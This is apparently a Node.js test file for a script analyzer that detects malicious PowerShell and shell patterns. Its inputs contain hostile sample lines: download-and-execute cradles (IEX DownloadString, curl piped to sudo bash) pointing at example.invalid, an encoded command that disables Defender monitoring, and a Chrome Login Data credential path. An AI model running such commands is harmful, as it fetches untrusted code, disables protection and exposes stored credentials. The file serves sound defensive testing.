import test from "node:test";
import assert from "node:assert/strict";
import { analyzeScript, scriptLanguageForExtension } from "../dist/script-analyzer.js";

// Amostras sintéticas e inofensivas: nenhum URL real nem carga útil.
const ids = (r) => r.signals.map((s) => s.id).sort();

test("script administrativo normal não gera sinais", () => {
  const r = analyzeScript("Get-ChildItem C:\\Logs | Where-Object Length -gt 1MB | Remove-Item -WhatIf\n", "powershell");
  assert.deepEqual(r.signals, []);
  assert.deepEqual(r.combinations, []);
  assert.equal(r.score, 0);
});

test("descarregar e executar em PowerShell", () => {
  const r = analyzeScript("IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')", "powershell");
  assert.deepEqual(ids(r), ["download-cradle", "dynamic-execution"]);
  assert.deepEqual(r.combinations, ["download-and-execute"]);
});

test("-EncodedCommand é descodificado uma vez e analisado", () => {
  const inner = "Set-MpPreference -DisableRealtimeMonitoring $true";
  const b64 = Buffer.from(inner, "utf16le").toString("base64");
  const r = analyzeScript(`powershell -nop -w hidden -enc ${b64}`, "powershell");
  assert.equal(r.decodedLayers, 1);
  assert.ok(ids(r).includes("encoded-command"));
  assert.ok(ids(r).includes("defender-tamper"));
  assert.ok(ids(r).includes("hidden-window"));
  assert.ok(r.combinations.includes("protection-tamper"));
});

test("base64 que não é UTF-16 não conta como comando codificado", () => {
  const r = analyzeScript(`tool -e ${Buffer.from("just some ascii bytes here!!").toString("base64")}`);
  assert.equal(r.decodedLayers, 0);
});

test("shell: curl para sh", () => {
  const r = analyzeScript("curl -fsSL http://example.invalid/i.sh | sudo bash\n", "shell");
  assert.ok(ids(r).includes("pipe-to-shell"));
  assert.ok(r.combinations.includes("download-and-execute"));
});

test("acesso a credenciais do browser e ofuscação por char codes", () => {
  const chars = Array.from({ length: 25 }, (_, i) => `[char]${65 + (i % 20)}`).join("+");
  const r = analyzeScript(`$p = "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data"; $x = ${chars}`, "powershell");
  assert.ok(ids(r).includes("credential-store-access"));
  assert.ok(ids(r).includes("char-code-obfuscation"));
});

test("extensões conhecidas e pontuação limitada a 100", () => {
  assert.equal(scriptLanguageForExtension(".PS1"), "powershell");
  assert.equal(scriptLanguageForExtension(".vbe"), "vbscript");
  assert.equal(scriptLanguageForExtension(".txt"), "unknown");
  const all = "IEX DownloadString AmsiUtils Set-MpPreference -DisableX schtasks /create \\Login Data WScript.Shell curl http://x | sh -w hidden";
  assert.equal(analyzeScript(all).score, 100);
});
